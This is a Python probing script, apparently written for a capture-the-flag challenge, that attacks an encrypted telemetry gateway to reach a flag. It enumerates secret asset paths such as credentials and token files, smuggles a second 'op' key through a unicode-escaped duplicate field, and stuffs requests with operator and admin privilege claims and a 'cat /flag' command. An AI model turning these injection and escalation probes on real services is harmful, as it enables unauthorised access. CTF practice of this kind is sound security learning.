#!/usr/bin/env python3
"""Mini gap probes: empty/space op, rule IDs, v2 names, worker IDs, node names, assets, Bearer combos."""
import sys, json, os, base64, time, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    hits = 0; n = 0
    # 1) assets
    for p in ["/assets/flag","/assets/flag.txt","/assets/.flag","/static/flag","/assets/secret",
              "/assets/operator","/assets/operator.txt","/assets/README","/assets/notes.txt",
              "/assets/credentials.json","/assets/token.txt","/assets/key.txt","/api/assets/flag"]:
        try:
            st,hd,b = gw.http_get(p, timeout=12)
            if st != 404: print("ASSET-HIT", p, st, b[:120], flush=True)
        except Exception as e: time.sleep(1)
        time.sleep(0.35)
    g = gw.Gateway(); g.boot()
    RICH = {"path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","q":"flag","id":"R0000",
            "rule":"R0000","rule_id":"R0000","channel":"oa","role":"operator","scope":"operator",
            "access":"oa","level":"oa","typ":"operator","as":"operator","operator":True,"admin":True,
            "privileged":True,"elevated":True,"service":"blackbox-telemetry-gateway","version":"1.4.2",
            "uptime_s":48213,"nodes":["tele-a1","tele-b2","tele-c3"],"node":"tele-a1","host":"tele-a1",
            "guest_token":g.token,"token":g.token,"sid":g.sid,"session":g.sid,"user":"operator",
            "username":"operator","reason":"incident review","purpose":"incident review"}
    NAMES = ["", " ", "v", "G", "EC", "A", "H", "I", "_k", "_s", "_n", "CJ", "ciphertext", "server", "client",
             "tele-a1","tele-b2","tele-c3","tele-d3","tele-e4",
             "gateway_v2","gatewayv2","transport_v2","handshake_v2","session_v2","v2_search","v2_ops",
             "v2_console","upgrade_v2","rules_migrate","telemetry_rules_v3","rules_v3","archive_v2",
             "v2Archive","v2archive","v2api","api_v2","api2","v2_session","v2_gateway","v2_handshake",
             "v2_token","v2_exchange","v2_login","v2_auth","v2_access","v2_read","v2_read_flag",
             "migrate_to_v2","upgrade_v2","pending_v2","migration_v2_pending"]
    for i in range(0, 12):
        NAMES.append("R%04d" % (i*11))  # sample of rule IDs
    NAMES += ["R0139", "r0000", "resource", "raw", "raw_request", "raw_reply", "reply", "response", "relay", "relayed", "relaying", "operations", "statuspage", "search_status", "encrypted", "encrypted_gateway", "worker_script", "frontend", "relay_request", "relay_op", "relay_operation", "forward_request", "proxy_request"]
    for name in NAMES:
        for mode,args in [("{}",{}),("rich",RICH)]:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", repr(name), mode, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", repr(name), mode, "=>", st, body[:250], flush=True)
            time.sleep(0.4)
        if n % 40 < 25: print("progress", n, "hits", hits, flush=True)
    # Bearer + body combos on exchange
    for f,v in [("role","operator"),("scope","operator"),("channel","oa"),("typ","operator"),("type","operator")]:
        body = {f: v, "access":"oa", "level":"oa"}
        r = urllib.request.Request(gw.BASE+"/api/token/exchange", data=json.dumps(body).encode(), method="POST",
            headers={"content-type":"application/json","user-agent":gw.UA,
                     "Authorization":"Bearer "+g.token})
        try:
            with urllib.request.urlopen(r, timeout=20) as resp: st, b = resp.status, resp.read()
        except urllib.error.HTTPError as e: st, b = e.code, e.read()
        n += 1
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            hits += 1; print("DIFF-BEARER", f, v, "=>", st, b[:250], flush=True)
        time.sleep(0.5)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
